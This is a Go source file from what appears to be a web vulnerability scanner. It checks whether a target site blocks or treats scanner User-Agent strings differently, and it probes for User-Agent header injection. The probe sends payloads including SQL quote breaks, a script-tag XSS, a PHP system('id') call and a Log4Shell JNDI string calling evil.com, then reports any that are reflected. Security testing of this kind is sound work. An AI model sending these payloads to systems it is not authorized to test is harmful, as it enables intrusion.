// Package vuln_web: user-agent.go UA 头检测（异常 UA/扫描器 UA 识别）。
// 检测目标是否对扫描器 UA 做了特殊响应（如返回 403、不同内容），并识别 UA 头注入风险。
package vuln_web

import (
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"gosm/lib/config"
	"gosm/lib/core"
	"gosm/lib/utils"
)

// UAChecker UA 头检测器
type UAChecker struct {
	client  *http.Client
	timeout time.Duration
}

// NewUAChecker 创建检测器
func NewUAChecker(timeout time.Duration) *UAChecker {
	if timeout <= 0 {
		timeout = 10 * time.Second
	}
	return &UAChecker{
		client:  utils.NewHTTPClient(timeout),
		timeout: timeout,
	}
}

// Check 检测目标对不同 UA 的响应差异
func (u *UAChecker) Check(target string) ([]core.Vulnerability, error) {
	var vulns []core.Vulnerability

	// 1. 基准响应（正常浏览器 UA）
	baseUA := config.DefaultUserAgents[0]
	baseBody, baseStatus, err := u.fetch(target, baseUA)
	if err != nil {
		return nil, err
	}

	// 2. 扫描器 UA 检测：使用扫描器 UA 是否被拦截
	for _, scannerUA := range config.ScannerUserAgents {
		body, status, err := u.fetch(target, scannerUA)
		if err != nil {
			continue
		}
		// 状态码差异（403/406/429 提示被拦截）
		if status == 403 || status == 406 || status == 429 {
			vulns = append(vulns, core.Vulnerability{
				Name:        "扫描器 UA 拦截",
				Severity:    "info",
				Category:    "UA",
				Target:      target,
				Evidence:    fmt.Sprintf("scanner_ua=%s status=%d (base=%d)", scannerUA, status, baseStatus),
				Description: fmt.Sprintf("目标 %s 对扫描器 UA（%s）返回 %d，可识别扫描器并伪装 UA 绕过", target, scannerUA, status),
				Remediation: "不应仅依赖 UA 识别扫描器；结合行为分析与速率限制；WAF 规则需更鲁棒。",
				Discovered:  time.Now().Unix(),
			})
			break
		}
		// 响应内容差异显著
		if status == baseStatus && !similarUAContent(baseBody, body) {
			vulns = append(vulns, core.Vulnerability{
				Name:        "UA 响应差异",
				Severity:    "info",
				Category:    "UA",
				Target:      target,
				Evidence:    fmt.Sprintf("scanner_ua=%s base_len=%d scan_len=%d", scannerUA, len(baseBody), len(body)),
				Description: fmt.Sprintf("目标 %s 对扫描器 UA 与浏览器 UA 返回不同响应，提示存在基于 UA 的内容差异", target),
				Remediation: "对所有 UA 提供一致的安全基线；不应仅基于 UA 做安全决策。",
				Discovered:  time.Now().Unix(),
			})
			break
		}
	}

	// 3. UA 头注入检测：UA 中注入特殊字符
	uaInjectionPayloads := []string{
		"Mozilla/5.0'--",
		"Mozilla/5.0\"--",
		"Mozilla/5.0<script>alert(1)</script>",
		"Mozilla/5.0<?php system('id');?>",
		"Mozilla/5.0${jndi:ldap://evil.com/x}",
	}
	for _, payload := range uaInjectionPayloads {
		body, _, err := u.fetch(target, payload)
		if err != nil {
			continue
		}
		// 检查响应是否回显了 payload（提示 UA 头未过滤）
		if strings.Contains(body, payload) {
			vulns = append(vulns, core.Vulnerability{
				Name:        "User-Agent 头注入",
				Severity:    "medium",
				Category:    "HeaderInjection",
				Target:      target,
				Evidence:    fmt.Sprintf("ua_payload=%s reflected", payload),
				Description: fmt.Sprintf("目标 %s 将 User-Agent 头未过滤直接回显，可能存在 SQL 注入/XSS/日志注入等风险", target),
				Remediation: "对所有 HTTP 头做输入校验与输出转义；不将 UA 直接写入 HTML/SQL/日志未转义。",
				References:  []string{"https://owasp.org/www-community/attacks/HTTP_Response_Splitting"},
				Discovered:  time.Now().Unix(),
			})
			break
		}
	}

	return vulns, nil
}

// fetch 用指定 UA 获取响应
func (u *UAChecker) fetch(target, ua string) (string, int, error) {
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return "", 0, err
	}
	req.Header.Set("User-Agent", ua)
	resp, err := u.client.Do(req)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", resp.StatusCode, err
	}
	return string(body), resp.StatusCode, nil
}

// similarUAContent 判断两次响应内容是否相似（基于长度比与首尾字符）
func similarUAContent(a, b string) bool {
	if a == b {
		return true
	}
	if len(a) == 0 || len(b) == 0 {
		return false
	}
	la, lb := len(a), len(b)
	ratio := float64(min(la, lb)) / float64(max(la, lb))
	if ratio < 0.9 {
		return false
	}
	// 首尾 100 字符相同视为相似
	prefix := min(100, min(la, lb))
	if a[:prefix] != b[:prefix] {
		return false
	}
	return true
}

// IsScannerUA 判断 UA 是否为已知扫描器 UA
func IsScannerUA(ua string) bool {
	lower := strings.ToLower(ua)
	for _, scannerUA := range config.ScannerUserAgents {
		if strings.Contains(lower, strings.ToLower(scannerUA)) {
			return true
		}
	}
	scannerKeywords := []string{
		"scan", "nikto", "nmap", "sqlmap", "nessus", "acunetix",
		"openvas", "burp", "owasp", "zap", "w3af", "dirbuster",
		"gobuster", "ffuf", "wfuzz", "hydra", "masscan",
	}
	for _, kw := range scannerKeywords {
		if strings.Contains(lower, kw) {
			return true
		}
	}
	return false
}

// BuildUAFromConfig 从配置中获取随机 UA
func BuildUAFromConfig() string {
	if len(config.DefaultUserAgents) == 0 {
		return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) gosm/1.0"
	}
	return config.DefaultUserAgents[0]
}
